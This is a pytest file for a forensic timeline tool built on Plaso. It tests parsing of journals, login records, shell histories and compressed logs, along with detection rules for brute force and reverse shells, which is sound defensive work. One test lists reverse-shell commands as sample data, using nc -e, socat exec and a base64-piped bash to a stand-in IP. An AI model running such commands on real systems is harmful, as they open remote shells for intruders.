    assert launcher.selinux.SELinuxTextPlugin().CheckRequiredFormat(None, reader) == accepted
    assert (reader.lines, reader.lines_size) == (line, len(line))  # Other parsers get the same


def test_plaso_reads_journals_of_any_kind(launcher):
    # Such as those with binary fields of a crashed program, and old ones after new ones
    entries, warnings = read_journal(launcher, {1: ([5], 0)}, times=2)
    assert (entries, warnings) == ([{"real_time": 5, "data": (False, "AUXV=\\xff")}] * 2, 0)


def journal(entries, signature=b"LPKSHHRH", array=0, objects=(), header_size=256):
    """A journal with this number of entries in its header, and with objects: (type, contents)."""
    data = signature.ljust(88, b"\0") + struct.pack("<Q", header_size) + bytes(56) + struct.pack("<Q", entries)
    data = (data + bytes(16) + struct.pack("<Q", array)).ljust(256, b"\0")
    for kind, content in objects:
        data += struct.pack("<B7xQ", kind, 16 + len(content)) + content + bytes(-len(content) % 8)
    return data + bytes(4096)


EMPTY_JOURNAL = [(5, bytes(5328)), (4, bytes(3000)), (7, b"seal" * 12)]


def read_journal(launcher, arrays, header=None, times=1):
    """Let the parser read a journal with these arrays of entries: offset -> (offsets of entries, next array)."""
    file = io.BytesIO(header or journal(1, array=1))
    file.arrays = {
        offset: SimpleNamespace(entry_object_offsets=entries, next_entry_array_offset=following)
        for offset, (entries, following) in arrays.items()
    }
    entries, warnings = [], []
    mediator = SimpleNamespace(ProduceEventData=entries.append, ProduceExtractionWarning=warnings.append)
    parser = launcher.systemd_journal.SystemdJournalParser()
    for _ in range(times):
        parser.ParseFileObject(mediator, file)
    return entries, len(warnings)


def test_a_damaged_entry_does_not_end_a_journal(launcher):
    # Other entries often follow it on a host that lost power or was running at the time of the snapshot
    entries, warnings = read_journal(launcher, {1: ([5, 0, -1, 6], 2), 2: ([-2, -3, 7, 0, 0], 0)}, times=2)
    assert ([entry["real_time"] for entry in entries], warnings) == ([5, 6, 7] * 2, 6)


def test_a_journal_with_many_damaged_entries_does_not_take_long(launcher):
    started = time.monotonic()
    _, warnings = read_journal(launcher, {1: ([-1] * 100_000, 0)})
    assert 100 <= warnings <= 1000 and time.monotonic() - started < 5


def test_a_journal_that_leads_back_to_its_start_is_an_error(launcher):
    with pytest.raises(launcher.errors.ParseError):
        read_journal(launcher, {1: ([5], 2), 2: ([6], 1)})


def test_a_journal_without_entries_is_not_an_error(launcher):
    # systemd makes one when it starts the next file
    assert read_journal(launcher, {}, header=journal(0, objects=EMPTY_JOURNAL)) == ([], 0)


@pytest.mark.parametrize("header", [
    journal(0, array=1),
    journal(0, objects=[*EMPTY_JOURNAL, (3, bytes(64))]),  # An entry that the header does not count
    journal(0, objects=[(5, bytes(5000) + b"x")]),  # A table that is not empty, or something else
    journal(0, objects=[(4, bytes(16))])[:-1] + b"x",
    journal(0, header_size=9000),
    journal(0, header_size=0),
])
def test_a_journal_is_not_empty_because_its_header_says_so(launcher, header):
    entries, warnings = read_journal(launcher, {1: ([5], 0)}, header=header)
    assert entries or warnings


@pytest.mark.parametrize("arrays, count, read", [
    ({1: ([5, 0, 0, 6], 0)}, 4, 2),  # The array does not have all that the header counts
    ({1: ([5], 0)}, 9, 1),
    ({1: ([5, 1000], 0)}, 2, 1),  # An entry without anything but its time
])
def test_entries_of_a_journal_that_are_gone_are_an_error(launcher, arrays, count, read):
    entries, warnings = read_journal(launcher, arrays, header=journal(count, array=1))
    assert (len(entries), warnings) == (read, 1)


def test_a_running_host_can_have_added_an_entry_that_the_header_does_not_count(launcher):
    assert read_journal(launcher, {1: ([5, 6], 0)})[1] == 0


@pytest.mark.parametrize("is_stopped", [True, False])
def test_a_file_that_plaso_gave_up_is_recorded(launcher, is_stopped):
    # It stops a worker without an event for 15 minutes, which then only leaves the file
    warnings = []
    mediator = SimpleNamespace(ProduceExtractionWarning=lambda message, path_spec: warnings.append(path_spec))
    process = launcher.extraction_process.ExtractionWorkerProcess()
    process._ProcessPathSpec(lambda worker: setattr(worker, "_abort", is_stopped), mediator, "/x")
    assert warnings == (["/x"] if is_stopped else [])


def test_plaso_does_not_fail_on_files_of_ordinary_systems(launcher):
    # Two console fonts of Ubuntu, and files of a login screen of SUSE
    fonts, history = launcher.pls_recall.PlsRecallParser(), launcher.opera.OperaGlobalHistoryParser()
    assert [fonts._VerifyFirstRecord(None, record) for record in (float("nan"), float("inf"), 1.0)] == [False, False, True]
    assert [history._IsValidUrl(url) for url in ("//x[1", "http://x")] == [False, True]


def test_plaso_survives_settings_that_it_cannot_decode(launcher):
    plugin = launcher.preprocessors.FileArtifactPreprocessorPlugin()
    for settings in (b"h\xff", ["A list where Plaso expects a dictionary"]):
        with pytest.raises(launcher.errors.PreProcessFail):
            plugin._ParseFileEntry(None, settings)


def test_a_time_that_is_too_large_does_not_end_the_extraction(launcher):
    # Any user can write one, such as in ~/.zsh_history. Plaso warns about an event without a time.
    assert launcher.dates.DateTimeValues().GetPlasoTimestamp() is None


def login_record(kind=7, user=b"root", arm=False):
    layout = "<hxxi32s4s32s256shhqqq16s20x4x" if arm else "<hxxi32s4s32s256shhiii16s20x"
    return struct.pack(layout, kind, 1, b"pts/0", b"ts/0", user, b"203.0.113.9", 0, 0, 5, 1_700_000_000, 7, b"")


class PlasoFile(io.BytesIO):
    def get_size(self):
        return len(self.getvalue())


@pytest.mark.parametrize("name, data, is_read", [
    ("wtmp", login_record(arm=True) * 24, True),
    ("btmp-20250101", login_record() + login_record(kind=99) + login_record() * 23, True),
    ("wtmp.1", login_record() * 24, True),
    ("wtmp.1.gz", login_record(arm=True) * 24, True),
    ("x", login_record(arm=True) * 24, False),
])
def test_plaso_reads_all_login_records(launcher, name, data, is_read):
    # Plaso gives the name of a compressed file only in this form
    mediator = SimpleNamespace(GetDisplayName=lambda: f"GZIP:/mnt/evidence/var/log/{name}")
    expected = login_record() * 24 if is_read else data
    result = launcher.utmp.UtmpParser().ParseFileObject(mediator, PlasoFile(data))
    assert result == (len(expected), expected)


@pytest.mark.parametrize("make", [os.mkfifo, lambda path: path.write_text("TZif")], ids=["fifo", "file"])
def test_plaso_does_not_wait_for_the_other_end_of_a_pipe(plaso, disk, make):
    # It ignores case in this path, but other programs do not
    (disk / "etc").mkdir()
    make(disk / "etc/LocalTime")
    assert plaso(time_limits={"log2timeline": 5}).status == "success"


def write_log(path, name, content):
    (path / name).parent.mkdir(parents=True, exist_ok=True)
    compress = {".gz": gzip.compress, ".xz": lzma.compress, ".bz2": bz2.compress}.get(Path(name).suffix, bytes)
    (path / name).write_bytes(compress(content))


LOGS = [
    "auth.log", "secure", "syslog", "messages-20241105", "cron", "auth.log.1", "syslog.2.gz", "secure-20241105.xz",
    "kern.log", "user.log.1", "daemon.log", "mail.log", "mail.err", "maillog", "warn", "localmessages", "ufw.log",
    "cron.log", "secure-20241105-1730764800", "messages-20241105.1.gz", "audit/audit.log", "audit/audit.log.1",
]


@pytest.mark.parametrize("name", LOGS)
def test_a_log_without_events_makes_the_result_partial(plaso, disk, name):
    # Plaso silently ignores a log if its first line is not one, such as after a crash
    write_log(disk / "var/log", name, b"\0Jan  1 00:00:01 h sshd[1]: Failed password for root\n")
    file_times = {"data_type": "fs:stat", "filename": f"{disk}/var/log/{name}", "message": "x"}
    result = plaso(events=[file_times])
    assert (result.status, result.errors_count) == ("partial", 1)
    assert list(result.metadata["not_analyzed"]) == [f"/var/log/{name}"]


@pytest.mark.parametrize("name", LOGS)
def test_a_log_with_events_or_without_content_is_not_an_error(plaso, disk, name):
    write_log(disk / "var/log", name, b"Jan  1 00:00:01 h x: y\n")
    write_log(disk / "var/log", "lastlog", b"x")
    write_log(disk / "var/log", "btmp", b"")
    write_log(disk / "var/log", "secure.5.gz", b"")
    write_log(disk / "var/log", "secure.4", b"")
    (disk / "var/log/syslog.d").mkdir()
    data_type = "selinux:line" if name.startswith("audit/") else "syslog:line"
    line = {"data_type": data_type, "filename": f"{disk}/var/log/{name}", "message": "x"}
    result = plaso(events=[line])
    assert (result.status, result.metadata["not_analyzed"]) == ("success", {})


@pytest.mark.parametrize("name, content, data_type", [
    ("var/log/auth.log", b"Jan  1 00:00:01 h x: y\n", "bash:history:entry"),
    ("var/log/audit/audit.log", b"type=X\n", "syslog:line"),
    ("var/log/journal/0a/system.journal", b"LPKSHHRH", "syslog:line"),
    ("var/log/wtmp", b"\7" + bytes(383), "syslog:line"),
    ("root/.bash_history", b"#1700000000\nid\n", "shell:zsh:history"),
    ("root/.zsh_history", b": 1700000000:0;id\n", "syslog:line"),
])
def test_a_log_that_plaso_took_for_another_kind_is_reported(plaso, disk, name, content, data_type):
    # With a line "#1700000000" in it, a system log is one command of a shell history
    write_log(disk, name, content)
    result = plaso(events=[{"data_type": data_type, "filename": f"{disk}/{name}", "message": "x"}])
    assert (result.status, list(result.metadata["not_analyzed"])) == ("partial", [f"/{name}"])


@pytest.mark.parametrize("names, status", [(["statistics"], "success"), ([], "success"), (["statistics", "mail"], "partial")])
def test_the_directory_of_sendmail_is_not_a_log(plaso, disk, names, status):
    # Its package on Red Hat systems has this directory
    (disk / "var/log/mail").mkdir(parents=True)
    for name in names:
        (disk / "var/log/mail" / name).touch()
    assert plaso().status == status


@pytest.mark.parametrize("name", ["auth.log", "syslog.2.gz", "audit/audit.log"])
def test_a_log_that_plaso_read_only_in_part_makes_the_result_partial(plaso, disk, name):
    # One warning can stand for the rest of the log
    write_log(disk / "var/log", name, b"Jan  1 00:00:01 h x: y\n")
    line = {"data_type": "syslog:line", "filename": f"{disk}/var/log/{name}", "message": "x"}
    result = plaso(events=[line], warnings={"text/syslog": 1}, warned=f"{disk}/var/log/{name}\ntype: GZIP")
    assert (result.status, list(result.metadata["not_analyzed"])) == ("partial", [f"/var/log/{name}"])


@pytest.mark.parametrize("has_events, name, content, problem", [
    (True, "wtmp", login_record() * 2, None),
    (False, "wtmp", login_record() * 2, "no events"),
    (False, "wtmp-20241105.gz", login_record(arm=True) * 24, "no events"),
    (False, "btmp.1", bytes(384), None),
    (True, "btmp", login_record() + b"x", "other than login records"),
    (True, "wtmp.1.zst", b"x", "other than login records"),
    (True, "journal/0a/system.journal", journal(1), None),
    (False, "journal/0a/system.journal", journal(1), "no events"),
    (False, "journal/0a/system@0b-1.journal~", journal(1), "no events"),
    (False, "journal/0a/user-1000.journal", journal(1, signature=bytes(8)), "Not a journal"),
    (True, "journal/0a/system.journal", lzma.compress(journal(1)), "Not a journal"),
    (False, "journal/0a/system.journal", journal(0, objects=EMPTY_JOURNAL), None),
    (False, "journal/0a/system.journal", journal(0, objects=[(3, bytes(64))]), "no events"),
    (False, "journal/0a/system.journal", journal(0)[:150], "no events"),
    (False, "journal/0a/system.journal", b"", None),
    (False, "journal/0a/x", b"x", None),
])
def test_login_histories_and_journals_must_have_events(plaso, disk, has_events, name, content, problem):
    write_log(disk / "var/log", name, content)
    data_type = "systemd:journal" if "journal" in name else "linux:utmp:event"
    event = {"data_type": data_type if has_events else "fs:stat", "filename": f"{disk}/var/log/{name}", "message": "x"}
    result = plaso(events=[event])
    assert list(result.metadata["not_analyzed"]) == ([f"/var/log/{name}"] if problem else [])
    assert problem is None or problem in result.metadata["not_analyzed"][f"/var/log/{name}"]


def test_a_login_history_with_an_unusual_user_name_is_complete(plaso, disk):
    # Plaso warns about a name that it cannot decode, but keeps the login
    write_log(disk / "var/log", "btmp", login_record(user=b"\x81"))
    event = {"data_type": "linux:utmp:event", "filename": f"{disk}/var/log/btmp", "message": "x"}
    assert plaso(events=[event], warned=f"{disk}/var/log/btmp").status == "success"


def test_a_login_history_that_is_too_large_to_convert_is_reported(plaso, disk, monkeypatch):
    write_log(disk / "var/log", "btmp", login_record(arm=True) * 24)
    event = {"data_type": "linux:utmp:event", "filename": f"{disk}/var/log/btmp", "message": "x"}

    def prepare(tool):
        monkeypatch.setattr(sys.modules[type(tool).__module__], "MAX_LOGIN_HISTORY_BYTES", 9000, raising=False)

    assert list(plaso(events=[event], prepare=prepare).metadata["not_analyzed"]) == ["/var/log/btmp"]


@pytest.mark.parametrize("link", ["wtmp", "btmp", "audit", "journal/0a"])
def test_a_login_history_or_journal_on_another_volume_is_reported(plaso, disk, link):
    (disk / "var/log/journal").mkdir(parents=True)
    (disk / "var/log" / link).symlink_to("/vol/x")
    assert list(plaso().metadata["not_analyzed"]) == [f"/var/log/{link}"]


BASH = b"#1700000000\nid\n"
ZSH = b": 1700000000:0;id\n"


@pytest.mark.parametrize("has_events, name, content, is_reported", [
    (True, ".bash_history", BASH, False),
    (False, ".bash_history", BASH, True),
    (False, ".bash_history", b"ls\n" * 400000 + BASH, True),
    (False, ".bash_history", b"ls\n# 17\necho #1700000000\n", False),  # Nothing for a timeline
    (False, ".bash_history", ZSH, False),
    (True, ".zsh_history", ZSH, False),
    (False, ".zsh_history", ZSH, True),
    (False, ".zsh_history", b"ls\n", False),
])
def test_shell_histories_with_times_must_have_events(plaso, disk, has_events, name, content, is_reported):
    # Plaso silently ignores a history that starts with a byte that is not UTF-8, or with two commands
    write_log(disk / "home/a", name, content)
    data_type = "bash:history:entry" if name == ".bash_history" else "shell:zsh:history"
    event = {"data_type": data_type if has_events else "fs:stat", "filename": f"{disk}/home/a/{name}", "message": "x"}
    result = plaso(events=[event])
    assert list(result.metadata["not_analyzed"]) == ([f"/home/a/{name}"] if is_reported else [])


@pytest.mark.parametrize("name, times", [(".bash_history", BASH), (".zsh_history", ZSH)])
@pytest.mark.parametrize("compress", [
    gzip.compress, lambda data: gzip.compress(data)[:-9], lambda data: bz2.compress(data) * 2,
    lambda data: lzma.compress(data) * 2, lambda data: b"\x28\xb5\x2f\xfd" + data,
])
def test_a_compressed_shell_history_is_reported(plaso, disk, name, times, compress):
    # No shell writes one, and Plaso may read only a part of it
    write_log(disk / "home/a", name, compress(times))
    data_type = "bash:history:entry" if name == ".bash_history" else "shell:zsh:history"
    event = {"data_type": data_type, "filename": f"{disk}/home/a/{name}", "message": "x"}
    result = plaso(events=[event])
    assert (result.status, list(result.metadata["not_analyzed"])) == ("partial", [f"/home/a/{name}"])


def test_shell_histories_in_linked_homes_are_checked(plaso, disk):
    (disk / "home").mkdir()
    (disk / "home/a").symlink_to("/data/a")
    (disk / "home/b").symlink_to("/vol/b")
    write_log(disk / "data/a", ".bash_history", BASH)
    assert sorted(plaso().metadata["not_analyzed"]) == ["/home/a/.bash_history", "/home/b"]


@pytest.mark.parametrize("path", ["var/log/auth.log", "root/.bash_history", "var/log/wtmp"])
def test_a_link_to_a_pipe_in_place_of_a_log_is_reported(plaso, disk, path):
    (disk / path).parent.mkdir(parents=True)
    os.mkfifo(disk / "p")
    (disk / path).symlink_to("/p")
    assert list(plaso().metadata["not_analyzed"]) == [f"/{path}"]


def test_a_history_that_was_turned_off_is_reported_as_that(plaso, disk):
    (disk / "root").mkdir()
    (disk / "root/.bash_history").symlink_to("/dev/null")
    assert "/dev/null" in plaso().metadata["not_analyzed"]["/root/.bash_history"]


GOOD_LINE = b"Jan  1 00:00:01 h x: y\n"


@pytest.mark.parametrize("name, content, status", [
    ("syslog.1.gz", gzip.compress(GOOD_LINE) + bytes(1024), "success"),  # Padded, as on a tape
    ("syslog.1.gz", gzip.compress(GOOD_LINE) + gzip.compress(GOOD_LINE), "success"),
    ("syslog.1.gz", gzip.compress(GOOD_LINE * 9)[:-9], "partial"),
    ("syslog.1.xz", lzma.compress(GOOD_LINE), "success"),
    # Plaso reads only the first stream of these
    ("syslog.1.xz", lzma.compress(GOOD_LINE) + lzma.compress(GOOD_LINE), "partial"),
    ("syslog.1.bz2", bz2.compress(GOOD_LINE) + bz2.compress(GOOD_LINE), "partial"),
    ("syslog.1.bz2", bz2.compress(GOOD_LINE) + bz2.compress(b""), "success"),
    # It does not look at the name
    ("syslog", lzma.compress(GOOD_LINE), "success"),
    ("syslog", lzma.compress(GOOD_LINE) + lzma.compress(GOOD_LINE), "partial"),
    ("syslog.1", bz2.compress(GOOD_LINE) + bz2.compress(GOOD_LINE), "partial"),
    ("syslog", gzip.compress(GOOD_LINE * 9)[:-9], "partial"),
], ids=[
    "padded", "two-gz", "cut-off", "xz", "two-xz", "two-bz2", "empty-bz2",
    "unnamed-xz", "unnamed-two-xz", "unnamed-two-bz2", "unnamed-cut-off",
])
def test_a_compressed_log_is_checked_to_its_end(plaso, disk, name, content, status):
    (disk / "var/log").mkdir(parents=True)
    (disk / "var/log" / name).write_bytes(content)
    line = {"data_type": "syslog:line", "filename": f"{disk}/var/log/{name}", "message": "x"}
    result = plaso(events=[line])
    assert (result.status, len(result.metadata["not_analyzed"])) == (status, status == "partial")


def test_checking_a_compressed_log_ends_in_time(plaso, disk, monkeypatch):
    write_log(disk / "var/log", "secure.1.gz", b"x" * 10)

    def prepare(tool):
        monkeypatch.setattr(sys.modules[type(tool).__module__], "read_log", late, raising=False)

    def late(*args):
        raise TimeoutError("late")
        yield

    result = plaso(prepare=prepare)
    assert result.metadata["analysis_errors"] == ["late"]


@pytest.mark.parametrize("has_events", [True, False])
@pytest.mark.parametrize(
    "link, target, path",
    [
        ("var", "data/var", "/data/var/log/syslog"),
        ("var/log", "/data/var/log", "/data/var/log/syslog"),
        ("var/log/syslog", "/data/x", "/data/x"),
    ],
)
def test_a_log_behind_a_link_on_this_volume_is_found(plaso, disk, link, target, path, has_events):
    # Plaso gives the path of the file itself
    (disk / path[1:]).parent.mkdir(parents=True)
    (disk / path[1:]).write_text("x\n")
    (disk / link).parent.mkdir(parents=True, exist_ok=True)
    (disk / link).symlink_to(target)
    line = {"data_type": "syslog:line" if has_events else "fs:stat", "filename": f"{disk}{path}", "message": "x"}
    result = plaso(events=[line])
    assert list(result.metadata["not_analyzed"]) == ([] if has_events else ["/var/log/syslog"])


@pytest.mark.parametrize(
    "path, target",
    [
        ("var", "/vol"),
        ("var/log", "/vol"),
        ("var/log/journal", "/vol/journal"),
        ("var/log/auth.log", "/vol/auth.log"),
        ("root/.bash_history", "/dev/null"),
        ("home/a/.zsh_history", "/vol/history"),
        ("home", "/vol"),
    ],
)
def test_a_log_on_another_volume_makes_the_result_partial(plaso, disk, path, target):
    (disk / path).parent.mkdir(parents=True, exist_ok=True)
    (disk / "vol").mkdir()
    (disk / path).symlink_to(target)
    result = plaso()
    assert (result.status, list(result.metadata["not_analyzed"])) == ("partial", [f"/{path}"])


def test_checking_the_logs_ends_in_time(plaso, disk, monkeypatch):
    write_log(disk / "var/log", "secure", b"x")

    def prepare(tool):
        monkeypatch.setattr(sys.modules[type(tool).__module__], "LOG_CHECK_TIME_LIMIT", -1)

    result = plaso(prepare=prepare)
    assert (result.status, result.errors_count) == ("partial", 1)


def test_a_failed_extraction_is_a_failed_result_without_a_timeline(plaso, aws):
    result = plaso(failing="log2timeline")
    assert result.status == "failed"
    assert result.errors_count == 1
    assert "timeline.plaso" not in uploaded(aws)


def test_an_extraction_that_leaves_no_events_is_a_failure(plaso):
    # Every mounted disk has file timestamps, so an empty timeline means nothing was read
    assert plaso(events=()).status == "failed"


@pytest.mark.parametrize("program", ["psort", "pinfo"])
def test_a_timeline_that_was_not_analyzed_is_partial_but_kept(program, plaso, aws):
    result = plaso(failing=program)
    assert result.status == "partial"
    assert result.errors_count == 1
    assert "timeline.plaso" in uploaded(aws)


def test_the_timeline_is_analyzed_even_if_its_events_were_not_counted(plaso):
    result = plaso(failing="pinfo")
    assert [f.rule_name for f in result.findings] == ["suspicious-/dev/tcp/"]


def test_the_events_written_before_an_export_was_stopped_are_analyzed(plaso):
    result = plaso(hanging="psort")
    assert result.status == "partial"
    assert [f.rule_name for f in result.findings] == ["suspicious-/dev/tcp/"]


def test_the_export_may_use_the_time_that_the_extraction_did_not(plaso, monkeypatch):
    timeouts = {}
    run = subprocess.run

    def record(command, **options):
        timeouts.setdefault(command[0], options["timeout"])
        return run(command, **options)

    monkeypatch.setattr(subprocess, "run", record)
    plaso()
    assert timeouts["psort"] > 2.9 * 3600


@pytest.mark.parametrize(
    "program, status", [("log2timeline", "failed"), ("pinfo", "partial"), ("psort", "partial")]
)
def test_a_program_that_hangs_is_stopped(program, status, plaso, aws):
    result = plaso(hanging=program)
    assert result.status == status
    assert ("timeline.plaso" in uploaded(aws)) == (status == "partial")


def test_the_time_limits_fit_in_the_task_limit(make_tool):
    # The workflow stops the task after 4 hours, before anything is uploaded
    _, module = make_tool("log2timeline")
    assert sum(module.TIME_LIMITS.values()) < 3.9 * 3600


@pytest.mark.parametrize("line", ["{broken", "[]"])
def test_events_that_cannot_be_read_make_the_result_partial(line, plaso):
    result = plaso(events=(line, SHELL))
    assert result.status == "partial"
    assert len(result.findings) == 1


def test_an_event_without_a_message_does_not_end_the_analysis(plaso):
    result = plaso(events=({"data_type": None, "message": None}, SHELL))
    assert result.status == "success"
    assert len(result.findings) == 1


@pytest.mark.parametrize(
    "data_type, message, title",
    [
        ("syslog:ssh:login", "Successful login of user: root using authentication method: password", "SSH Password Auth"),
        ("syslog:ssh:login", "Successful login of user: root using authentication method: publickey", "SSH Key Auth"),
        ("syslog:ssh:failed_connection", "Unsuccessful connection of user: root", "Auth Failure"),
        ("syslog:line", "[sshd, pid: 1] Failed password for root from 192.0.2.7", "Auth Failure"),
    ],
)
def test_ssh_logins_are_found_under_the_names_plaso_gives_them(data_type, message, title, plaso):
    result = plaso(events=({"data_type": data_type, "message": message, "timestamp": 1},))
    assert [f.title for f in result.findings] == [f"Timeline: {title}"]


def test_logins_are_found_on_hosts_that_have_only_a_journal(plaso):
    failure = {"data_type": "systemd:journal", "message": "h [sshd, pid: 1] Failed password for root"}
    login = {"data_type": "systemd:journal", "message": "h [sshd, pid: 2] Accepted publickey for root"}
    findings = plaso(events=[failure] * 101 + [login]).findings
    titles = [f.title for f in findings]
    assert titles.count("Timeline: Auth Failure") == 101
    assert titles.count("Timeline: SSH Key Auth") == 1
    assert "auth-failure-cluster" in [f.rule_name for f in findings]


def test_plaso_and_its_format_libraries_are_pinned():
    # Plaso releases only work with library versions from around the same date
    requirements = (Path(__file__).parents[1] / "log2timeline-tool/requirements.txt").read_text()
    for name in ("plaso", "acstore", "artifacts", "dfdatetime", "dfvfs", "dfwinreg", "dtfabric"):
        assert re.search(rf"^{name}==\d{{8}}$", requirements, re.MULTILINE), name


def old_file(number):
    return {"data_type": "fs:stat", "message": f"OS:/usr/share/doc/{number} Type: file", "timestamp": number}


def failed_login(number):
    message = f"[sshd, pid: {number}] Failed password for root from 192.0.2.7 port {number} ssh2"
    return {"data_type": "syslog:line", "message": message, "timestamp": number}


def test_recent_events_are_analyzed_after_many_old_ones(plaso):
    # psort writes the oldest events first, so a limit hides the most recent activity
    result = plaso(events=[*(old_file(n) for n in range(100_001)), SHELL])
    assert result.status == "success"
    assert [f.rule_name for f in result.findings] == ["suspicious-/dev/tcp/"]


def test_a_brute_force_is_found_although_every_attempt_has_its_own_process(plaso):
    result = plaso(events=[failed_login(n) for n in range(150)])
    clusters = [f for f in result.findings if f.rule_name == "auth-failure-cluster"]
    assert [f.metadata["count"] for f in clusters] == [150]


def test_equal_events_of_one_second_are_all_counted(plaso):
    # Traditional logs have no smaller unit of time
    result = plaso(events=[failed_login(1)] * 150)
    clusters = [f for f in result.findings if f.rule_name == "auth-failure-cluster"]
    assert [f.metadata["count"] for f in clusters] == [150]


def test_a_few_failed_logins_are_not_a_brute_force(plaso):
    result = plaso(events=[failed_login(n) for n in range(100)])
    assert "auth-failure-cluster" not in {f.rule_name for f in result.findings}


def test_a_rule_that_matches_endlessly_keeps_its_first_and_last_events_and_says_so(plaso):
    result = plaso(events=[*(failed_login(n) for n in range(5000)), SHELL])
    logins = [f for f in result.findings if f.rule_name == "syslog:line-Failed password"]
    assert len(logins) == 1000
    assert "pid: 0]" in logins[0].description and "pid: 4999]" in logins[-1].description
    omitted = [f for f in result.findings if f.rule_name == "events-not-listed"]
    assert [(f.metadata["count"], f.severity) for f in omitted] == [(4000, logins[0].severity)]
    assert "suspicious-/dev/tcp/" in {f.rule_name for f in result.findings}


def windows_event(identifier, strings):
    return {
        "data_type": "windows:evtx:record",
        "event_identifier": identifier,
        "message": f"[{identifier} / 0x{identifier:04x}] Provider identifier: x Strings: {strings}",
        "timestamp": 1,
    }


def test_windows_events_are_identified_by_their_number_not_their_text(plaso):
    # The attacker chooses the user name of a failed logon
    result = plaso(events=[windows_event(4625, "['user4624', '4688']")] * 101)
    rules = {f.rule_name for f in result.findings}
    assert rules == {"windows:evtx:record-4625", "auth-failure-cluster"}


@pytest.mark.parametrize("command, rules", [
    ("rsync -e ssh /srv backup:/srv", []),
    ("/usr/bin/rsync -az -e ssh /srv backup:/srv", []),
    ("nc -e /bin/sh 203.0.113.9 4444", ["suspicious-nc--e"]),
    ("/bin/nc.traditional 203.0.113.9 4444 -e /bin/sh", ["suspicious-nc--e"]),
    ("echo L3RtcC94 | base64 -d | bash", ["suspicious-command"]),
    ("socat tcp:203.0.113.9:4444 exec:/bin/sh", ["suspicious-command"]),
])
def test_a_copy_over_ssh_is_not_a_reverse_shell(plaso, command, rules):
    line = {"data_type": "syslog:cron:task_run", "message": f"Cron ran: {command} for user: root", "filename": "/x"}
    assert [f.rule_name for f in plaso(events=[line]).findings] == rules


def test_a_security_event_is_still_checked_for_suspicious_commands(plaso):
    result = plaso(events=[windows_event(4688, "['C:\\\\mimikatz.exe']")])
    assert {(f.rule_name, f.severity.value) for f in result.findings} == {
        ("windows:evtx:record-4688", "info"),
        ("suspicious-mimikatz", "critical"),
    }


def path_spec(location, *containers):
    """What Plaso writes for a file, or for the contents of a compressed one."""
    spec = {"__type__": "PathSpec", "type_indicator": "OS", "location": str(location)}
    for container in containers:
        spec = {"__type__": "PathSpec", "type_indicator": container, "parent": spec}
    return spec


# In this form Plaso 20240308 writes them for a file, a link, a compressed file, a name
# with a control character, and the root of the disk
@pytest.mark.parametrize(
    "path, names",
    [
        ("/root/x", lambda disk: {"filename": f"{disk}/root/x", "pathspec": path_spec(f"{disk}/root/x")}),
        ("/root/x", lambda disk: {"filename": f"{disk}/root/x", "pathspec": None}),
        ("/root/x", lambda disk: {"display_name": f"OS:{disk}/root/x"}),
        ("/x.gz", lambda disk: {"filename": f"{disk}/x.gz", "pathspec": path_spec(f"{disk}/x.gz", "GZIP")}),
        ("/a\nb", lambda disk: {"filename": f"{disk}/a\\x0ab", "pathspec": path_spec(f"{disk}/a\nb")}),
        ("/", lambda disk: {"filename": str(disk), "pathspec": None}),
        ("/mnt/evidence-2/x", lambda disk: {"filename": "/mnt/evidence-2/x"}),
    ],
)
def test_findings_name_a_file_by_its_path_on_the_disk(path, names, plaso, disk):
    # Like the other tools do, so that findings about one file can be matched
    message = "Failed password, bash -i"
    result = plaso(events=[{"data_type": "syslog:line", "message": message, "timestamp": 1, **names(disk)}])
    assert [f.file_path for f in result.findings] == [path, path]


def shell_in(path):
    return {**SHELL, "filename": str(path)}


@pytest.fixture
def hashed():
    """The paths that were read to hash them."""
    paths = []

    def record(tool):
        read = tool.reader.read_file_chunked
        tool.reader.read_file_chunked = lambda path: paths.append(path) or read(path)

    record.paths = paths
    return record


def test_the_file_of_a_finding_is_hashed_once(plaso, disk, hashed):
    (disk / "history").write_bytes(b"evil")
    result = plaso(events=[*[shell_in(disk / "history")] * 3, failed_login(1)], prepare=hashed)
    hashes = [f.metadata.get("sha256") for f in result.findings if f.file_path]
    assert hashes == [hashlib.sha256(b"evil").hexdigest()] * 3
    assert hashed.paths == ["/history"]


def test_only_regular_files_are_hashed(plaso, disk, hashed):
    (disk / "directory").mkdir()
    os.mkfifo(disk / "pipe")  # Opening it would wait forever
    (disk / "file").write_bytes(b"x")
    (disk / "link").symlink_to("file")
    names = ["directory", "pipe", "link", "missing"]
    result = plaso(events=[shell_in(disk / name) for name in names], prepare=hashed)
    assert result.status == "success"
    assert [f.metadata["sha256"] for f in result.findings] == [None] * 4
    assert all(f.metadata["sha256_error"] for f in result.findings)
    assert hashed.paths == []


@pytest.mark.parametrize("limit", ["scan", "hashes"])
def test_hashing_ends_in_time_and_findings_without_a_hash_say_so(plaso, disk, hashed, monkeypatch, limit):
    for number in range(50):
        (disk / f"{number}").write_bytes(b"x")

    def prepare(tool):
        hashed(tool)
        if limit == "scan":
            tool.config.scan_deadline = 0
        else:
            monkeypatch.setattr(sys.modules["src.snapshot_reader"], "HASH_TIME_LIMIT", -1)

    result = plaso(events=[shell_in(disk / f"{number}") for number in range(50)], prepare=prepare)
    assert (result.status, len(result.findings)) == ("success", 50)
    assert {(f.metadata["sha256"], f.metadata["sha256_error"]) for f in result.findings} == {
        (None, "The time limit was reached")
    }
    assert hashed.paths == []


def test_a_huge_file_does_not_use_up_the_time_of_the_task(plaso, disk, monkeypatch):
    (disk / "huge").touch()
    os.truncate(disk / "huge", 1024**4)  # sparse, so it takes no space on the disk

    def prepare(tool):
        monkeypatch.setattr(sys.modules["src.snapshot_reader"], "HASH_TIME_LIMIT", 0.5)

    started = time.monotonic()
    [finding] = plaso(events=[shell_in(disk / "huge")], prepare=prepare).findings
    assert time.monotonic() - started < 10
    assert finding.metadata["sha256_error"] == "The time limit was reached"
